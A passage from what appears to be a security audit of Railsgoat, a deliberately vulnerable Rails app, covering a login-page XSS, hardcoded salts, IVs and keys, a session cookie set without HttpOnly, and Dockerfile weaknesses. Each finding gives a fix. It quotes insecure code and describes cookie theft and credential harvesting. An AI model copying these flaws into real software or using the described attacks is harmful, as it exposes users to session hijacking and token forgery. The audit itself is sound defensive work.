  When a victim clicks it, the injected payload executes in the context of the login page origin. Since this is the authentication page, an attacker can steal session cookies / non-`HttpOnly` tokens, harvest credentials typed into the email/password fields by injecting a keylogger or a fake overlay form, or redirect the victim to a phishing clone of the login page. Because the payload lives in the URL fragment, it is not logged by most servers and bypasses many WAF rules, making this an effective phishing vector. The `try/catch` does not mitigate anything — it only hides errors from the attacker during testing.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb:2-4`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The access-token salt and the IV constant are hardcoded directly in the source tree. Anyone with read access to the repository (leaked repo, exposed CI logs, packaged artifacts, former employees, public repo fork) obtains the values used to derive/generate access tokens and to perform encryption. With the salt known, an attacker can forge valid access tokens (authentication bypass / privilege escalation), and a static IV reused across encryptions defeats IV randomness, enabling pattern analysis and potential plaintext recovery depending on the mode used. Additionally, `RG_IV` is 27 characters, which does not match a standard 16-byte AES block size, suggesting it may be truncated/padded in an ad-hoc, insecure manner at the call site. These secrets must be moved to environment variables or a secrets manager and rotated, since anything committed to history must be considered compromised.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798
- **Evidence**:
```
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A secret key is hardcoded directly in the source repository and used whenever the application runs outside production (development, test, staging-like deployments that don't set `RAILS_ENV=production`). Anyone with access to the codebase — including public/leaked repositories, package artifacts, or CI logs — learns the key. If this constant is used for token signing, encryption, or password hashing in non-production environments, an attacker who obtains the key can forge signed values, decrypt data, or escalate access in those environments. Additionally, because the production branch is empty, deploying with a misconfigured environment (e.g., `RAILS_ENV` unset or set to `development` on a server) silently falls back to this publicly known key. The key should be provided via environment variables or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [HIGH] Session cookie exposed to JavaScript via `httponly: false`
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session store explicitly disables the `HttpOnly` flag, so the `_railsgoat_session` cookie is readable via `document.cookie` from any JavaScript running in the application's origin. Any XSS vulnerability in the application (Railsgoat intentionally contains several) allows an attacker to exfiltrate the session cookie to an attacker-controlled server and hijack the victim's authenticated session, bypassing the protections that `HttpOnly` provides. Since the cookie-based session store carries all session state, stealing this cookie grants full account takeover until the session expires or is rotated. The fix is to remove `httponly: false` (Rails defaults to `httponly: true`) and additionally set `secure: true` so the cookie is only transmitted over HTTPS.

## openshift-configs/Dockerfile

### [MEDIUM] Container runs as root by default (no USER directive)
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
...
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`. The `chgrp -R 0` / `chmod g+rwX` lines show this image is intended for OpenShift's random-UID runs, but when deployed in plain Docker or Kubernetes (which do not enforce a random non-root UID), the application runs as root (UID 0). Any code-execution or dependency-supply compromise in the Rails app then runs with full root privileges inside the container, increasing the impact of container escape and allowing tampering with the image filesystem. Add an explicit `USER 1001` (or similar) so the image is safe on all runtimes.

### [MEDIUM] End-of-life base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.x reached end-of-life in March 2022 and the `ruby:2.6.5` Docker image (published late 2019) ships a Debian base, OpenSSL, and Ruby interpreter with numerous known, unpatched CVEs. No `apt-get upgrade` is performed either, so the image permanently contains all vulnerabilities present at build time. An attacker can exploit known interpreter/library CVEs reachable through the Rails application. The base image should be upgraded to a supported Ruby version and rebuilt regularly.

### [LOW] Application directory made group-writable
- **File**: `openshift-configs/Dockerfile:9-10`
- **CWE**: CWE-732 (Incorrect Permission Assignment for Critical Resource)
- **Evidence**:
```
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: `chmod -R g+rwX` makes every file in the application directory writable by the runtime group, including the application source and any configuration files baked into the image (`ADD . /myapp` at line 8). If the application process is compromised (e.g., via RCE through a web vulnerability), the attacker can modify application code and configuration that would otherwise be read-only, enabling persistence and tampering. Only the directories that genuinely need write access at runtime (e.g., `tmp/`, `log/`, storage paths) should be made writable.
